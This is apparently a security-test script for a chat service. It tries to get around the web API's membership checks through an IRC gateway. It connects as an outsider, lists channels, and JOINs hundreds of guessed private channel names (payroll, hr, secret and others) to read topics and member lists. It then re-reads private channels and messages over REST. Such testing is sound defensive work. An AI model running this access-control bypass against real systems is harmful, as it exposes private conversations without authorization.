#!/usr/bin/env bash
# ATTACK: go around the web API through the IRC gateway.
# RULE:   the gateway bridges the same channels, so the same membership rules must hold there.
# WHY IT MAY WORK: the gateway is a second front door written separately from the REST routes.
#         LIST can name every channel (private ones too), JOIN can skip the membership check and
#         answer with the topic, and a JOIN that adds us as a member opens the REST routes too.
# HOW:    log in to port 6667 with our own token, LIST, then JOIN every "#slug/name" the gateway
#         or the API showed us plus common channel names in each known workspace; read TOPIC and
#         NAMES answers, then re-read those channels over REST in case the JOIN made us a member.
set -uo pipefail
cd "$(dirname "$0")"; . ./_lib.sh
attack <<'PY'
from _lib import *
t, me = outsider()
scout(t)
irc = Irc(t)
if irc.ok:
    irc.send("LIST")
    irc.read(2.5)
    common = ["general", "random", "private", "secret", "admin", "leads", "leadership", "exec", "execs", "board",
              "management", "staff", "internal", "confidential", "finance", "payroll", "hr", "legal", "security",
              "ops", "dev", "engineering", "sales", "support", "announcements", "team", "test"]
    chans = set(re.findall(r"#[a-z0-9-]{2,32}/[A-Za-z0-9_-]+", irc.text))
    for s in sorted(KNOWN["slugs"]):
        for n in sorted(KNOWN["names"]) + common:
            chans.add(f"#{s}/{n}")
    for c in sorted(chans)[:400]:
        if not alive(): break
        irc.send(f"JOIN {c}", f"TOPIC {c}", f"NAMES {c}")
    irc.read(5, idle=1.2)
    irc.close()
    get("/api/workspaces", t)
    for s in sorted(KNOWN["slugs"]):
        get(f"/api/workspaces/{s}?include_private=1&include_archived=1", t)
    for cid in channel_ids():
        if not alive(): break
        pages(f"/api/channels/{cid}/messages", t)
PY
